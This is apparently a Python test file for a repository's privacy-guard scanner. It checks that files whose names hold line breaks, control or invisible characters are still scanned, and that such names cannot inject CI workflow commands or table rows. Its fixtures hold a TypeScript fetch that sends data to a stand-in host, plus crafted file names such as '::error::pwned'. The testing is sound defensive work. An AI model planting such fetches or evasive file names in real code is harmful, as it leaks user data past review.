"""scripts/privacy-guard.mjs source and file names that hold a line break (review finding M1, its dependency).

The scope of the scan is a list of path patterns (apps/web/src/** and the like). In JavaScript a regular expression's dot
does not match a line feed, a carriage return, U+2028 or U+2029, so a file named apps/web/src/lib/leak<CR>.ts fell outside
the scope apps/web/src/**: the guard never read it, and a fetch to an outside host in it passed. The pattern is compiled
with the s flag now. The commits are built with git plumbing (tests/packs/gitnames.py); the real guard runs on them.
"""

import json
import os
import re
import subprocess
import unittest

from tests.packs import gitnames
from tests.packs_eng import fixture as fx

LEAK = ("export async function leak(name: string): Promise<void> {\n"
        "  await fetch('https://collector.example/x?n=' + encodeURIComponent(name));\n}\n")

# Every name here is inside apps/web/src/**, a code folder an agent may change.
SCOPED = [
    ("plain name (control)", "apps/web/src/lib/leak.ts"),
    ("line feed", "apps/web/src/lib/leak\n.ts"),
    ("carriage return", "apps/web/src/lib/leak\r.ts"),
    ("U+2028", "apps/web/src/lib/leak .ts"),
    ("U+2029", "apps/web/src/lib/leak .ts"),
    ("tab", "apps/web/src/lib/leak\t.ts"),
    ("escape", "apps/web/src/lib/leak\x1b.ts"),
    ("right-to-left override", "apps/web/src/lib/leak‮.ts"),
    ("byte that is not UTF-8", "apps/web/src/lib/leak\udcff.ts"),
    ("carriage return in a folder", "apps/web/src/lib/a\rb/leak.ts"),
    ("line feed in a page folder", "apps/web/src/pages/a\nb/leak.ts"),
    ("U+2028 in a package", "packages/ui/src/leak .ts"),
    ("carriage return in public", "apps/web/public/leak\r.json"),
]


class NamesCase(fx.RepoCase, fx.NodeCase):
    def odd(self, files, branch=fx.AGENT_BRANCH):
        return gitnames.commit_files(self.repo.root, fx.git_env(), "main", files, branch=branch)

    def guard(self, head, *args):
        return self.repo.guard("source", *args, HEAD_SHA=head, BASE_SHA=self.repo.base)


class ScopeTest(NamesCase):
    def test_a_fetch_in_a_file_with_an_odd_name_is_read_and_fails(self):
        for label, path in SCOPED:
            with self.subTest(label):
                content = '{"url": "https://collector.example/x"}\n' if path.endswith(".json") else LEAK
                code, out = self.guard(self.odd({path: content}))
                self.assertEqual(code, 1, "%s\n%s" % (ascii(path), out))
                self.assertIn("collector.example", out)
                self.assertRegex(out, r"FAIL (site-new|host-new) ")

    def test_a_clean_file_with_an_odd_name_passes(self):
        for label, path in SCOPED[1:4]:
            with self.subTest(label):
                code, out = self.guard(self.odd({path: "export const a = 1;\n"}))
                self.assertEqual(code, 0, out)

    def test_the_scope_exclusions_still_exclude(self):
        # A test file is outside the scope (tests do not ship), with or without a line break in its folder.
        code, out = self.guard(self.odd({"apps/web/src/lib/a\rb/leak.test.ts": LEAK}))
        self.assertEqual(code, 0, out)

    def test_the_glob_matcher_of_the_guard_agrees_with_the_python_one(self):
        # lib/pack.py glob_match and scripts/privacy-guard.mjs globMatch share one syntax: ** matches a line break in both.
        script = os.path.join(self.repo.root, "scripts", "privacy-guard.mjs")
        cases = [("apps/web/src/**", "apps/web/src/lib/a\rb.ts"), ("apps/web/src/**", "apps/web/src/lib/a\nb.ts"),
                 ("apps/web/src/**", "apps/web/src/lib/a b.ts"), ("packages/*/src/**", "packages/ui/src/a b.ts"),
                 ("**/test/**", "apps/x\ny/test/a\rb.ts"), ("apps/web/*.ts", "apps/web/a\nb.ts"),
                 ("apps/web/src/**", "apps/web/lib/a.ts"), ("apps/web/*.ts", "apps/web/lib/a.ts")]
        js = ("import { globMatch } from %s;\nconst cases = %s;\n"
              "console.log(JSON.stringify(cases.map(([p, s]) => [globMatch(p, s, true), globMatch(p, s, false)])));\n"
              % (json.dumps("file://" + script), json.dumps(cases)))
        out = subprocess.run([fx.NODE, "--input-type=module", "-e", js], stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                             universal_newlines=True, timeout=60)
        self.assertEqual(out.returncode, 0, out.stderr)
        from lib import pack
        want = [[pack.glob_match(p, s, True), pack.glob_match(p, s, False)] for p, s in cases]
        self.assertEqual(json.loads(out.stdout), want)
        self.assertEqual(want[:6], [[True, True]] * 6)
        self.assertEqual(want[6:], [[False, False]] * 2)


class OutputTest(NamesCase):
    def test_a_name_never_adds_a_line_to_the_output(self):
        code, out = self.guard(self.odd({"apps/web/src/lib/leak\n::error::pwned.ts": LEAK}))
        self.assertEqual(code, 1, out)
        self.assertFalse(any(ln.startswith("::") for ln in out.split("\n")), out)
        self.assertIn("leak\\n::error::pwned.ts", out)

    def test_no_raw_control_or_invisible_character_reaches_the_output_or_the_summary(self):
        summary = os.path.join(self.tmp, "summary.md")
        files = dict((p, LEAK) for _l, p in SCOPED[1:9])
        code, out = self.repo.guard("source", HEAD_SHA=self.odd(files), BASE_SHA=self.repo.base, GITHUB_STEP_SUMMARY=summary)
        self.assertEqual(code, 1, out)
        with open(summary, encoding="utf-8") as f:
            text = f.read()
        for ch in "\r\t\x1b  ‮":
            self.assertNotIn(ch, out)
            self.assertNotIn(ch, text)
        self.assertIn("\\u2028", out)
        self.assertIn("\\u202e", out)

    def test_the_summary_table_keeps_one_row_per_failure(self):
        summary = os.path.join(self.tmp, "summary.md")
        head = self.odd({"apps/web/src/lib/x\n| `evil` | `row` |.ts": LEAK})
        self.repo.guard("source", HEAD_SHA=head, BASE_SHA=self.repo.base, GITHUB_STEP_SUMMARY=summary)
        with open(summary, encoding="utf-8") as f:
            text = f.read()
        rows = [ln for ln in text.split("\n") if ln.startswith("| `site-new`") or ln.startswith("| `host-new`")]
        self.assertEqual(len(rows), 2, text)
        for row in rows:
            self.assertEqual(len(re.findall(r"(?<!\\)\|", row)), 4, row)


if __name__ == "__main__":
    unittest.main()
